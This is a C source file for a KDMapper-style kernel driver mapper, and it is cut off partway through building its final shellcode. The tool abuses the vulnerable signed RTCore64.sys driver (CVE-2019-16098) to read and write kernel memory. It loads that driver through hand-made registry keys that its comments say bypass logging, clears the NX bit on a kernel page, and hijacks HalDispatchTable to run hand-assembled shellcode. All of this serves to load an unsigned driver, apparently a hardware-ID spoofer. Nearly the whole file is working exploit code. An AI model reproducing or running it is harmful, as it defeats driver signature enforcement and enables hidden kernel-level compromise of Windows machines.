/*
 * mapper.c — KDMapper-style manual kernel driver mapper
 * cut by lil bro
 *
 * Uses vulnerable signed MSI Afterburner driver (RTCore64.sys) to map
 * unsigned driver into kernel memory. No disk trace, no service
 * registration, no signature check.
 *
 * Build: cl /W4 /O2 mapper.c advapi32.lib ntdll.lib /Fe:mapper.exe
 * Usage: mapper.exe hwidspoof.sys
 * Requires: Administrator + RTCore64.sys in same folder
 */

#include <windows.h>
#include <winternl.h>
#include <psapi.h>
#include <stdio.h>
#include <stdlib.h>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "ntdll.lib")
#pragma comment(lib, "psapi.lib")

/* ================================================================== */
/*  MSI AFTERBURNER RTCore64 DRIVER DEFINITIONS                       */
/* ================================================================== */

#define VULN_DEVICE_NAME   "\\\\.\\RTCore64"
#define VULN_DRIVER_FILE   "RTCore64.sys"
#define VULN_SERVICE_NAME  "RTCore64"

/*
 * RTCore64.sys IOCTL codes (MSI Afterburner kernel driver)
 * CVE-2019-16098 — exposes arbitrary physical/virtual memory R/W
 */
#define RTCORE_READ_PHYS    0x80002048
#define RTCORE_WRITE_PHYS   0x8000204C
#define RTCORE_READ_MEM     0x80002050
#define RTCORE_WRITE_MEM    0x80002054
#define RTCORE_READ_MSR     0x80002068
#define RTCORE_READ_PCI     0x80002058

#pragma pack(push, 1)

typedef struct _RTCORE_MEMORY {
    BYTE     Pad0[8];
    ULONG64  Address;
    BYTE     Pad1[8];
    ULONG    ReadSize;    /* 1, 2, 4 for byte/word/dword read */
    ULONG    Value;       /* value for dword read/write */
    BYTE     Pad2[16];
} RTCORE_MEMORY;

typedef struct _RTCORE_MEMORY64 {
    BYTE     Pad0[8];
    ULONG64  Address;
    BYTE     Pad1[8];
    ULONG    ReadSize;
    ULONG    Pad2;
    ULONG64  Value64;
    BYTE     Pad3[8];
} RTCORE_MEMORY64;

#pragma pack(pop)

/* ntdll imports */
typedef NTSTATUS(NTAPI *pNtLoadDriver)(PUNICODE_STRING);
typedef NTSTATUS(NTAPI *pNtUnloadDriver)(PUNICODE_STRING);
typedef NTSTATUS(NTAPI *pRtlInitUnicodeString)(PUNICODE_STRING, PCWSTR);
typedef NTSTATUS(NTAPI *pRtlAdjustPrivilege)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);

static pNtLoadDriver         fnNtLoadDriver;
static pNtUnloadDriver       fnNtUnloadDriver;
static pRtlInitUnicodeString fnRtlInitUnicodeString;
static pRtlAdjustPrivilege   fnRtlAdjustPrivilege;

static HANDLE g_VulnDevice = INVALID_HANDLE_VALUE;

/* ================================================================== */
/*  PRIVILEGE ESCALATION                                              */
/* ================================================================== */

static BOOL EnablePrivilege(void)
{
    BOOLEAN wasEnabled;
    /* SeLoadDriverPrivilege = 10 */
    NTSTATUS status = fnRtlAdjustPrivilege(10, TRUE, FALSE, &wasEnabled);
    if (status != 0) {
        printf("[!] RtlAdjustPrivilege failed: 0x%08X\n", (unsigned)status);
        return FALSE;
    }
    return TRUE;
}

/* ================================================================== */
/*  RTCore64 DRIVER LOAD / UNLOAD                                     */
/* ================================================================== */

static BOOL LoadVulnDriver(const char *driverPath)
{
    char fullPath[MAX_PATH];
    char regPath[512];
    HKEY hk;
    DWORD type = 1;  /* SERVICE_KERNEL_DRIVER */
    DWORD start = 3; /* SERVICE_DEMAND_START */
    DWORD errorControl = 1;
    UNICODE_STRING driverReg;
    NTSTATUS status;
    wchar_t wRegPath[512];

    GetFullPathNameA(driverPath, MAX_PATH, fullPath, NULL);

    /* create service registry entry manually (bypasses SCM logging) */
    sprintf_s(regPath, sizeof(regPath),
              "SYSTEM\\CurrentControlSet\\Services\\%s", VULN_SERVICE_NAME);

    if (RegCreateKeyExA(HKEY_LOCAL_MACHINE, regPath, 0, NULL,
                        REG_OPTION_NON_VOLATILE, KEY_ALL_ACCESS, NULL, &hk, NULL) != ERROR_SUCCESS) {
        printf("[!] Cannot create service registry key\n");
        return FALSE;
    }

    char imagePath[MAX_PATH + 16];
    sprintf_s(imagePath, sizeof(imagePath), "\\??\\%s", fullPath);

    RegSetValueExA(hk, "ImagePath", 0, REG_SZ, (BYTE *)imagePath, (DWORD)strlen(imagePath) + 1);
    RegSetValueExA(hk, "Type", 0, REG_DWORD, (BYTE *)&type, sizeof(type));
    RegSetValueExA(hk, "Start", 0, REG_DWORD, (BYTE *)&start, sizeof(start));
    RegSetValueExA(hk, "ErrorControl", 0, REG_DWORD, (BYTE *)&errorControl, sizeof(errorControl));
    RegCloseKey(hk);

    /* load via NtLoadDriver */
    swprintf_s(wRegPath, 512, L"\\Registry\\Machine\\SYSTEM\\CurrentControlSet\\Services\\%hs",
               VULN_SERVICE_NAME);
    fnRtlInitUnicodeString(&driverReg, wRegPath);

    status = fnNtLoadDriver(&driverReg);
    if (status != 0 && status != (NTSTATUS)0xC000010E /* already loaded */) {
        printf("[!] NtLoadDriver failed: 0x%08X\n", (unsigned)status);
        return FALSE;
    }

    /* open device */
    g_VulnDevice = CreateFileA(VULN_DEVICE_NAME, GENERIC_READ | GENERIC_WRITE,
                                0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (g_VulnDevice == INVALID_HANDLE_VALUE) {
        printf("[!] Cannot open RTCore64 device: %lu\n", GetLastError());
        return FALSE;
    }

    printf("[+] RTCore64 driver loaded, device opened\n");
    return TRUE;
}

static void UnloadVulnDriver(void)
{
    UNICODE_STRING driverReg;
    wchar_t wRegPath[512];
    char regPath[512];

    if (g_VulnDevice != INVALID_HANDLE_VALUE) {
        CloseHandle(g_VulnDevice);
        g_VulnDevice = INVALID_HANDLE_VALUE;
    }

    swprintf_s(wRegPath, 512, L"\\Registry\\Machine\\SYSTEM\\CurrentControlSet\\Services\\%hs",
               VULN_SERVICE_NAME);
    fnRtlInitUnicodeString(&driverReg, wRegPath);
    fnNtUnloadDriver(&driverReg);

    /* clean registry */
    sprintf_s(regPath, sizeof(regPath),
              "SYSTEM\\CurrentControlSet\\Services\\%s", VULN_SERVICE_NAME);
    RegDeleteTreeA(HKEY_LOCAL_MACHINE, regPath);

    printf("[+] RTCore64 driver unloaded, traces cleaned\n");
}

/* ================================================================== */
/*  KERNEL MEMORY OPERATIONS VIA RTCore64                             */
/* ================================================================== */

/*
 * RTCore64 does NOT have MapPhysical/Memcpy IOCTLs like iqvw64e.
 * It exposes DWORD-at-a-time physical and virtual memory R/W.
 * We build bulk read/write on top of dword primitives.
 */

static BOOL RTCore_ReadDword(ULONG64 addr, ULONG *outVal, BOOL physical)
{
    RTCORE_MEMORY req = {0};
    DWORD returned;
    DWORD ioctl = physical ? RTCORE_READ_PHYS : RTCORE_READ_MEM;

    req.Address  = addr;
    req.ReadSize = 4;

    if (!DeviceIoControl(g_VulnDevice, ioctl,
                         &req, sizeof(req), &req, sizeof(req), &returned, NULL))
        return FALSE;

    *outVal = req.Value;
    return TRUE;
}

static BOOL RTCore_WriteDword(ULONG64 addr, ULONG val, BOOL physical)
{
    RTCORE_MEMORY req = {0};
    DWORD returned;
    DWORD ioctl = physical ? RTCORE_WRITE_PHYS : RTCORE_WRITE_MEM;

    req.Address  = addr;
    req.ReadSize = 4;
    req.Value    = val;

    return DeviceIoControl(g_VulnDevice, ioctl,
                           &req, sizeof(req), &req, sizeof(req), &returned, NULL);
}

/* bulk virtual memory read — dword at a time */
static BOOL RTCore_ReadMem(ULONG64 addr, PVOID outBuf, ULONG size)
{
    PULONG dst = (PULONG)outBuf;
    ULONG  i;

    for (i = 0; i + 4 <= size; i += 4) {
        if (!RTCore_ReadDword(addr + i, &dst[i / 4], FALSE))
            return FALSE;
    }
    /* handle trailing bytes */
    if (i < size) {
        ULONG last = 0;
        if (!RTCore_ReadDword(addr + i, &last, FALSE))
            return FALSE;
        memcpy((BYTE *)outBuf + i, &last, size - i);
    }
    return TRUE;
}

/* bulk virtual memory write — dword at a time */
static BOOL RTCore_WriteMem(ULONG64 addr, PVOID inBuf, ULONG size)
{
    PULONG src = (PULONG)inBuf;
    ULONG  i;

    for (i = 0; i + 4 <= size; i += 4) {
        if (!RTCore_WriteDword(addr + i, src[i / 4], FALSE))
            return FALSE;
    }
    if (i < size) {
        ULONG last = 0;
        RTCore_ReadDword(addr + i, &last, FALSE);
        memcpy(&last, (BYTE *)inBuf + i, size - i);
        if (!RTCore_WriteDword(addr + i, last, FALSE))
            return FALSE;
    }
    return TRUE;
}

/* bulk physical memory read */
static BOOL RTCore_ReadPhys(ULONG64 physAddr, PVOID outBuf, ULONG size)
{
    PULONG dst = (PULONG)outBuf;
    ULONG  i;

    for (i = 0; i + 4 <= size; i += 4) {
        if (!RTCore_ReadDword(physAddr + i, &dst[i / 4], TRUE))
            return FALSE;
    }
    if (i < size) {
        ULONG last = 0;
        if (!RTCore_ReadDword(physAddr + i, &last, TRUE))
            return FALSE;
        memcpy((BYTE *)outBuf + i, &last, size - i);
    }
    return TRUE;
}

/* bulk physical memory write */
static BOOL RTCore_WritePhys(ULONG64 physAddr, PVOID inBuf, ULONG size)
{
    PULONG src = (PULONG)inBuf;
    ULONG  i;

    for (i = 0; i + 4 <= size; i += 4) {
        if (!RTCore_WriteDword(physAddr + i, src[i / 4], TRUE))
            return FALSE;
    }
    if (i < size) {
        ULONG last = 0;
        RTCore_ReadDword(physAddr + i, &last, TRUE);
        memcpy(&last, (BYTE *)inBuf + i, size - i);
        if (!RTCore_WriteDword(physAddr + i, last, TRUE))
            return FALSE;
    }
    return TRUE;
}

/*
 * Compatibility wrappers — match the old Intel_* calling convention
 * so the rest of the mapper doesn't change much.
 * RTCore doesn't map physical memory into userspace, so we
 * emulate Intel_Memcpy via virtual memory R/W.
 */
static BOOL Intel_Memcpy(ULONG64 dest, ULONG64 src, ULONG64 size)
{
    /* if both addresses look like kernel addresses, use virtual R/W */
    BYTE *tmpBuf = (BYTE *)malloc((size_t)size);
    BOOL ok = FALSE;

    if (!tmpBuf) return FALSE;

    /* src might be usermode or kernel */
    if (src < 0x7FFFFFFFFFFF) {
        /* usermode source — just memcpy to temp */
        memcpy(tmpBuf, (PVOID)(ULONG_PTR)src, (size_t)size);
    } else {
        /* kernel source — read via RTCore */
        if (!RTCore_ReadMem(src, tmpBuf, (ULONG)size)) {
            free(tmpBuf);
            return FALSE;
        }
    }

    if (dest < 0x7FFFFFFFFFFF) {
        /* usermode dest — just memcpy */
        memcpy((PVOID)(ULONG_PTR)dest, tmpBuf, (size_t)size);
        ok = TRUE;
    } else {
        /* kernel dest — write via RTCore */
        ok = RTCore_WriteMem(dest, tmpBuf, (ULONG)size);
    }

    free(tmpBuf);
    return ok;
}

/* physical memory map emulation — RTCore reads directly, no mapping needed */
static BOOL Intel_MapPhysical(ULONG64 physAddr, ULONG size, ULONG64 *outVirt, ULONG64 *outSection)
{
    /* allocate a local buffer and read physical memory into it */
    BYTE *buf = (BYTE *)VirtualAlloc(NULL, size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!buf) return FALSE;

    if (!RTCore_ReadPhys(physAddr, buf, size)) {
        VirtualFree(buf, 0, MEM_RELEASE);
        return FALSE;
    }

    *outVirt    = (ULONG64)buf;
    *outSection = physAddr;  /* store phys addr for writeback */
    return TRUE;
}

static BOOL Intel_UnmapPhysical(ULONG64 virtAddr, ULONG64 sectionHandle)
{
    /* sectionHandle holds the original phys addr — not needed for RTCore */
    if (virtAddr)
        VirtualFree((PVOID)(ULONG_PTR)virtAddr, 0, MEM_RELEASE);
    return TRUE;
}

/* ================================================================== */
/*  KERNEL BASE FINDER                                                */
/* ================================================================== */

static ULONG64 GetKernelBase(void)
{
    LPVOID drivers[1024];
    DWORD needed;

    if (EnumDeviceDrivers(drivers, sizeof(drivers), &needed)) {
        if (needed >= sizeof(LPVOID) && drivers[0] != NULL) {
            printf("[+] Kernel base: 0x%p\n", drivers[0]);
            return (ULONG64)drivers[0];
        }
    }
    printf("[!] EnumDeviceDrivers failed: %lu\n", GetLastError());
    return 0;
}

/* ================================================================== */
/*  KERNEL EXPORT RESOLVER                                            */
/* ================================================================== */

static ULONG64 GetKernelExport(ULONG64 kernelBase, const char *funcName)
{
    /* load ntoskrnl usermode copy to find export RVA */
    HMODULE localNtos = LoadLibraryExA("ntoskrnl.exe", NULL, DONT_RESOLVE_DLL_REFERENCES);
    if (!localNtos) return 0;

    ULONG64 localAddr = (ULONG64)GetProcAddress(localNtos, funcName);
    if (!localAddr) {
        FreeLibrary(localNtos);
        return 0;
    }

    ULONG64 offset = localAddr - (ULONG64)localNtos;
    FreeLibrary(localNtos);

    return kernelBase + offset;
}

/* ================================================================== */
/*  PE MANUAL MAP                                                     */
/* ================================================================== */

/*
 * Find PTE_BASE by reading MiGetPteAddress from ntoskrnl.
 * MiGetPteAddress begins with: mov rax, <PTE_BASE>
 * which is: 48 C7 C0 xx xx xx xx (or 48 B8 for movabs)
 */
static ULONG64 FindPteBase(ULONG64 kernelBase)
{
    HMODULE localNtos = LoadLibraryExA("ntoskrnl.exe", NULL, DONT_RESOLVE_DLL_REFERENCES);
    if (!localNtos) return 0;

    ULONG64 localAddr = (ULONG64)GetProcAddress(localNtos, "MmGetVirtualForPhysical");
    if (!localAddr) { FreeLibrary(localNtos); return 0; }

    ULONG64 offset = localAddr - (ULONG64)localNtos;
    ULONG64 kernelFunc = kernelBase + offset;
    FreeLibrary(localNtos);

    BYTE code[64];
    if (!RTCore_ReadMem(kernelFunc, code, 64)) return 0;

    for (int i = 0; i < 50; i++) {
        if (code[i] == 0x48 && code[i+1] == 0xB8) {
            ULONG64 val = *(ULONG64 *)(code + i + 2);
            if ((val & 0xFFFF000000000000ULL) == 0xFFFF000000000000ULL) {
                printf("[+] PTE_BASE: 0x%llX\n", (unsigned long long)val);
                return val;
            }
        }
    }
    return 0;
}

static ULONG64 GetPteAddress(ULONG64 pteBase, ULONG64 va)
{
    return pteBase + ((va >> 12) << 3);
}

/*
 * Find ntoskrnl .data section virtual address (writable kernel memory).
 */
static ULONG64 FindNtoskrnlDataSection(ULONG64 kernelBase, ULONG *outSize)
{
    BYTE peHeader[0x1000];
    IMAGE_DOS_HEADER *dos;
    IMAGE_NT_HEADERS64 *nt;
    IMAGE_SECTION_HEADER *sec;

    if (!RTCore_ReadMem(kernelBase, peHeader, 0x1000))
        return 0;

    dos = (IMAGE_DOS_HEADER *)peHeader;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return 0;

    nt = (IMAGE_NT_HEADERS64 *)(peHeader + dos->e_lfanew);
    sec = IMAGE_FIRST_SECTION(nt);

    for (USHORT i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (memcmp(sec[i].Name, ".data", 5) == 0) {
            *outSize = sec[i].Misc.VirtualSize;
            return kernelBase + sec[i].VirtualAddress;
        }
    }
    return 0;
}

/*
 * Execute shellcode in kernel via HalDispatchTable hijack.
 * scratchAddr must be a kernel virtual address (executable+writable).
 * resultAddr is where the shellcode stores its return value.
 * Returns TRUE if execution succeeded.
 */
static BOOL ExecuteKernelShellcode(ULONG64 kernelBase, ULONG64 scratchAddr,
                                    BYTE *shellcode, ULONG scSize,
                                    ULONG64 resultAddr)
{
    ULONG64 fnHalDispatch = GetKernelExport(kernelBase, "HalDispatchTable");
    if (!fnHalDispatch) {
        printf("[!] Cannot resolve HalDispatchTable\n");
        return FALSE;
    }

    ULONG64 halEntry1Addr = fnHalDispatch + 8;

    /* save original HalDispatchTable[1] */
    ULONG64 originalHalFunc = 0;
    BYTE halBuf[8] = {0};
    Intel_Memcpy((ULONG64)halBuf, halEntry1Addr, 8);
    originalHalFunc = *(ULONG64 *)halBuf;

    printf("[*] Original HalDispatch[1]: 0x%p\n", (void *)(ULONG_PTR)originalHalFunc);

    /* save original bytes at scratch location */
    BYTE savedBytes[128];
    Intel_Memcpy((ULONG64)savedBytes, scratchAddr, scSize > 128 ? 128 : scSize);

    /* zero result area */
    BYTE zeros[8] = {0};
    Intel_Memcpy(resultAddr, (ULONG64)zeros, 8);

    /* write shellcode to kernel scratch address */
    Intel_Memcpy(scratchAddr, (ULONG64)shellcode, scSize);

    /* point HalDispatchTable[1] to our shellcode */
    Intel_Memcpy(halEntry1Addr, (ULONG64)&scratchAddr, 8);

    /* trigger execution */
    typedef NTSTATUS(NTAPI *pNtQueryIntervalProfile)(ULONG, PULONG);
    pNtQueryIntervalProfile NtQIP = (pNtQueryIntervalProfile)GetProcAddress(
        GetModuleHandleA("ntdll.dll"), "NtQueryIntervalProfile");

    if (NtQIP) {
        ULONG interval = 0;
        NtQIP(2, &interval);
    }

    /* restore HalDispatchTable[1] */
    Intel_Memcpy(halEntry1Addr, (ULONG64)&originalHalFunc, 8);

    /* restore original bytes at scratch */
    Intel_Memcpy(scratchAddr, (ULONG64)savedBytes, scSize > 128 ? 128 : scSize);

    printf("[+] HalDispatchTable restored\n");
    return TRUE;
}

static BOOL MapDriverToKernel(const char *driverPath, ULONG64 kernelBase)
{
    HANDLE hFile;
    DWORD  fileSize, bytesRead;
    BYTE  *fileBuffer = NULL;
    BYTE  *mappedImage = NULL;
    BOOL   success = FALSE;

    IMAGE_DOS_HEADER     *dos;
    IMAGE_NT_HEADERS64   *nt;
    IMAGE_SECTION_HEADER *sec;
    ULONG i;

    /* read driver file */
    hFile = CreateFileA(driverPath, GENERIC_READ, FILE_SHARE_READ,
                        NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        printf("[!] Cannot open driver file: %s\n", driverPath);
        return FALSE;
    }

    fileSize = GetFileSize(hFile, NULL);
    fileBuffer = (BYTE *)malloc(fileSize);
    if (!fileBuffer) { CloseHandle(hFile); return FALSE; }

    ReadFile(hFile, fileBuffer, fileSize, &bytesRead, NULL);
    CloseHandle(hFile);

    /* validate PE */
    dos = (IMAGE_DOS_HEADER *)fileBuffer;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) {
        printf("[!] Invalid PE: bad DOS signature\n");
        goto cleanup;
    }

    nt = (IMAGE_NT_HEADERS64 *)(fileBuffer + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) {
        printf("[!] Invalid PE: bad NT signature\n");
        goto cleanup;
    }

    if (nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) {
        printf("[!] Driver must be x64\n");
        goto cleanup;
    }

    printf("[*] Driver image size: 0x%X\n", nt->OptionalHeader.SizeOfImage);

    /* ============================================================ */
    /* TEST RTCore virtual R/W                                      */
    /* ============================================================ */

    {
        BYTE mzTest[2] = {0};
        if (!RTCore_ReadMem(kernelBase, mzTest, 2) || mzTest[0] != 'M' || mzTest[1] != 'Z') {
            printf("[!] RTCore virtual memory R/W failed (cannot read kernel MZ header)\n");
            printf("[!] RTCore64.sys version may be incompatible\n");
            goto cleanup;
        }
        printf("[+] RTCore virtual R/W verified (kernel MZ header OK)\n");
    }

    /* ============================================================ */
    /* FIND SCRATCH SPACE IN KERNEL .data SECTION                   */
    /* ============================================================ */

    ULONG dataSecSize = 0;
    ULONG64 dataSecAddr = FindNtoskrnlDataSection(kernelBase, &dataSecSize);
    if (!dataSecAddr || dataSecSize < 0x200) {
        printf("[!] Cannot find ntoskrnl .data section\n");
        goto cleanup;
    }

    /* use end of .data section as scratch (less likely to be in active use) */
    ULONG64 scratchAddr = dataSecAddr + dataSecSize - 0x200;
    ULONG64 resultAddr  = scratchAddr + 0x100;

    printf("[+] Scratch space: 0x%p (.data + 0x%X)\n",
           (void *)(ULONG_PTR)scratchAddr, dataSecSize - 0x200);

    /* ============================================================ */
    /* FIND PTE_BASE AND MAKE SCRATCH PAGE EXECUTABLE               */
    /* ============================================================ */

    ULONG64 pteBase = FindPteBase(kernelBase);
    ULONG64 originalPte = 0;
    ULONG64 scratchPte = 0;
    BOOL pteModified = FALSE;

    if (pteBase) {
        scratchPte = GetPteAddress(pteBase, scratchAddr);
        BYTE pteBuf[8];
        Intel_Memcpy((ULONG64)pteBuf, scratchPte, 8);
        originalPte = *(ULONG64 *)pteBuf;

        /* clear NX bit (bit 63) to make page executable */
        ULONG64 newPte = originalPte & ~(1ULL << 63);
        Intel_Memcpy(scratchPte, (ULONG64)&newPte, 8);
        pteModified = TRUE;
        printf("[+] PTE modified: NX bit cleared for scratch page\n");
    } else {
        printf("[!] Cannot find PTE_BASE, trying without PTE modification...\n");
    }

    /* ============================================================ */
    /* RESOLVE KERNEL EXPORTS                                       */
    /* ============================================================ */

    ULONG64 fnExAllocatePool = GetKernelExport(kernelBase, "ExAllocatePool");
    if (!fnExAllocatePool) {
        printf("[!] Cannot resolve ExAllocatePool\n");
        if (pteModified) Intel_Memcpy(scratchPte, (ULONG64)&originalPte, 8);
        goto cleanup;
    }

    /* ============================================================ */
    /* BUILD AND EXECUTE ExAllocatePool SHELLCODE                   */
    /* ============================================================ */

    ULONG imageSize = nt->OptionalHeader.SizeOfImage;

    printf("[*] Allocating kernel memory (%u bytes)...\n", imageSize);

    BYTE shellcode[80] = {0};
    ULONG scOffset = 0;

    /* mov ecx, 0 (NonPagedPool) */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0xC7;
    shellcode[scOffset++] = 0xC1;
    shellcode[scOffset++] = 0x00;
    shellcode[scOffset++] = 0x00;
    shellcode[scOffset++] = 0x00;
    shellcode[scOffset++] = 0x00;

    /* mov edx, imageSize */
    shellcode[scOffset++] = 0xBA;
    *(ULONG *)(shellcode + scOffset) = imageSize;
    scOffset += 4;

    /* mov rax, fnExAllocatePool */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0xB8;
    *(ULONG64 *)(shellcode + scOffset) = fnExAllocatePool;
    scOffset += 8;

    /* sub rsp, 0x28 */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0x83;
    shellcode[scOffset++] = 0xEC;
    shellcode[scOffset++] = 0x28;

    /* call rax */
    shellcode[scOffset++] = 0xFF;
    shellcode[scOffset++] = 0xD0;

    /* add rsp, 0x28 */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0x83;
    shellcode[scOffset++] = 0xC4;
    shellcode[scOffset++] = 0x28;

    /* mov r11, resultAddr */
    shellcode[scOffset++] = 0x49;
    shellcode[scOffset++] = 0xBB;
    *(ULONG64 *)(shellcode + scOffset) = resultAddr;
    scOffset += 8;

    /* mov [r11], rax */
    shellcode[scOffset++] = 0x49;
    shellcode[scOffset++] = 0x89;
    shellcode[scOffset++] = 0x03;

    /* ret */
    shellcode[scOffset++] = 0xC3;

    printf("[*] Hijacking HalDispatchTable for shellcode execution...\n");

    if (!ExecuteKernelShellcode(kernelBase, scratchAddr, shellcode, scOffset, resultAddr)) {
        if (pteModified) Intel_Memcpy(scratchPte, (ULONG64)&originalPte, 8);
        goto cleanup;
    }

    /* read ExAllocatePool result */
    ULONG64 kernelAlloc = 0;
    Intel_Memcpy((ULONG64)&kernelAlloc, resultAddr, 8);

    if (kernelAlloc == 0) {
        printf("[!] Kernel allocation failed (ExAllocatePool returned NULL)\n");
        if (pteModified) Intel_Memcpy(scratchPte, (ULONG64)&originalPte, 8);
        goto cleanup;
    }

    printf("[+] Kernel memory allocated at: 0x%p\n", (void *)(ULONG_PTR)kernelAlloc);

    /* ============================================================ */
    /* PREPARE LOCAL IMAGE                                          */
    /* ============================================================ */

    mappedImage = (BYTE *)VirtualAlloc(NULL, nt->OptionalHeader.SizeOfImage,
                                       MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!mappedImage) {
        printf("[!] VirtualAlloc failed\n");
        if (pteModified) Intel_Memcpy(scratchPte, (ULONG64)&originalPte, 8);
        goto cleanup;
    }

    memcpy(mappedImage, fileBuffer, nt->OptionalHeader.SizeOfHeaders);

    sec = IMAGE_FIRST_SECTION(nt);
    for (i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (sec[i].SizeOfRawData > 0) {
            memcpy(mappedImage + sec[i].VirtualAddress,
                   fileBuffer + sec[i].PointerToRawData,
                   sec[i].SizeOfRawData);
        }
    }

    /* ============================================================ */
    /* PROCESS RELOCATIONS                                          */
    /* ============================================================ */

    ULONG64 deltaBase = kernelAlloc - nt->OptionalHeader.ImageBase;

    if (nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size > 0) {
        IMAGE_BASE_RELOCATION *reloc = (IMAGE_BASE_RELOCATION *)
            (mappedImage + nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress);

        while (reloc->VirtualAddress && reloc->SizeOfBlock) {
            ULONG count = (reloc->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
            WORD *entries = (WORD *)((BYTE *)reloc + sizeof(IMAGE_BASE_RELOCATION));

            for (ULONG j = 0; j < count; j++) {
                WORD type   = entries[j] >> 12;
                WORD offset = entries[j] & 0xFFF;

                if (type == IMAGE_REL_BASED_DIR64) {
                    ULONG64 *patchAddr = (ULONG64 *)(mappedImage + reloc->VirtualAddress + offset);
                    *patchAddr += deltaBase;
                }
                else if (type == IMAGE_REL_BASED_HIGHLOW) {
                    ULONG *patchAddr = (ULONG *)(mappedImage + reloc->VirtualAddress + offset);
                    *patchAddr += (ULONG)deltaBase;
                }
            }

            reloc = (IMAGE_BASE_RELOCATION *)((BYTE *)reloc + reloc->SizeOfBlock);
        }
    }

    printf("[+] Relocations processed\n");

    /* ============================================================ */
    /* RESOLVE IMPORTS                                               */
    /* ============================================================ */

    if (nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].Size > 0) {
        IMAGE_IMPORT_DESCRIPTOR *imp = (IMAGE_IMPORT_DESCRIPTOR *)
            (mappedImage + nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress);

        while (imp->Name) {
            char *moduleName = (char *)(mappedImage + imp->Name);

            HMODULE localMod = LoadLibraryExA(moduleName, NULL, DONT_RESOLVE_DLL_REFERENCES);
            ULONG64 kernelModBase = 0;

            if (_stricmp(moduleName, "ntoskrnl.exe") == 0 ||
                _stricmp(moduleName, "NTOSKRNL.EXE") == 0 ||
                _stricmp(moduleName, "ntkrnlmp.exe") == 0) {
                kernelModBase = kernelBase;
            } else {
                kernelModBase = kernelBase;
            }

            IMAGE_THUNK_DATA64 *origThunk = (IMAGE_THUNK_DATA64 *)
                (mappedImage + (imp->OriginalFirstThunk ? imp->OriginalFirstThunk : imp->FirstThunk));
            IMAGE_THUNK_DATA64 *firstThunk = (IMAGE_THUNK_DATA64 *)
                (mappedImage + imp->FirstThunk);

            while (origThunk->u1.AddressOfData) {
                ULONG64 funcAddr = 0;

                if (origThunk->u1.Ordinal & IMAGE_ORDINAL_FLAG64) {
                    WORD ordinal = (WORD)(origThunk->u1.Ordinal & 0xFFFF);
                    if (localMod) {
                        ULONG64 localFunc = (ULONG64)GetProcAddress(localMod, MAKEINTRESOURCEA(ordinal));
                        if (localFunc)
                            funcAddr = kernelModBase + (localFunc - (ULONG64)localMod);
                    }
                } else {
                    IMAGE_IMPORT_BY_NAME *ibn = (IMAGE_IMPORT_BY_NAME *)
                        (mappedImage + origThunk->u1.AddressOfData);

                    if (localMod) {
                        ULONG64 localFunc = (ULONG64)GetProcAddress(localMod, ibn->Name);
                        if (localFunc)
                            funcAddr = kernelModBase + (localFunc - (ULONG64)localMod);
                    }

                    if (funcAddr == 0)
                        funcAddr = GetKernelExport(kernelBase, ibn->Name);
                }

                firstThunk->u1.Function = funcAddr;
                origThunk++;
                firstThunk++;
            }

            if (localMod) FreeLibrary(localMod);
            imp++;
        }
    }

    printf("[+] Imports resolved\n");

    /* ============================================================ */
    /* COPY IMAGE TO KERNEL MEMORY                                  */
    /* ============================================================ */

    printf("[*] Copying driver image to kernel memory...\n");
    Intel_Memcpy(kernelAlloc, (ULONG64)mappedImage, nt->OptionalHeader.SizeOfImage);
    printf("[+] Image copied: %u bytes\n", nt->OptionalHeader.SizeOfImage);

    /* ============================================================ */
    /* CALL DRIVER ENTRY                                            */
    /* ============================================================ */

    ULONG64 entryPoint = kernelAlloc + nt->OptionalHeader.AddressOfEntryPoint;
    printf("[*] Calling DriverEntry at 0x%p...\n", (void *)(ULONG_PTR)entryPoint);

    scOffset = 0;
    memset(shellcode, 0, sizeof(shellcode));

    /* xor rcx, rcx (DriverObject = NULL) */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0x31;
    shellcode[scOffset++] = 0xC9;

    /* xor rdx, rdx (RegistryPath = NULL) */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0x31;
    shellcode[scOffset++] = 0xD2;

    /* mov rax, entryPoint */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0xB8;
    *(ULONG64 *)(shellcode + scOffset) = entryPoint;
    scOffset += 8;

    /* sub rsp, 0x28 */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0x83;
    shellcode[scOffset++] = 0xEC;
    shellcode[scOffset++] = 0x28;

    /* call rax */
    shellcode[scOffset++] = 0xFF;
    shellcode[scOffset++] = 0xD0;

    /* add rsp, 0x28 */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0x83;
    shellcode[scOffset++] = 0xC4;
    shellcode[scOffset++] = 0x28;

    /* mov r11, resultAddr */
    shellcode[scOffset++] = 0x49;
    shellcode[scOffset++] = 0xBB;
    *(ULONG64 *)(shellcode + scOffset) = resultAddr;
    scOffset += 8;

    /* mov [r11], rax */
    shellcode[scOffset++] = 0x49;
    shellcode[scOffset++] = 0x89;
    shellcode[scOffset++] = 0x03;

    /* ret */
    shellcode[scOffset++] = 0xC3;

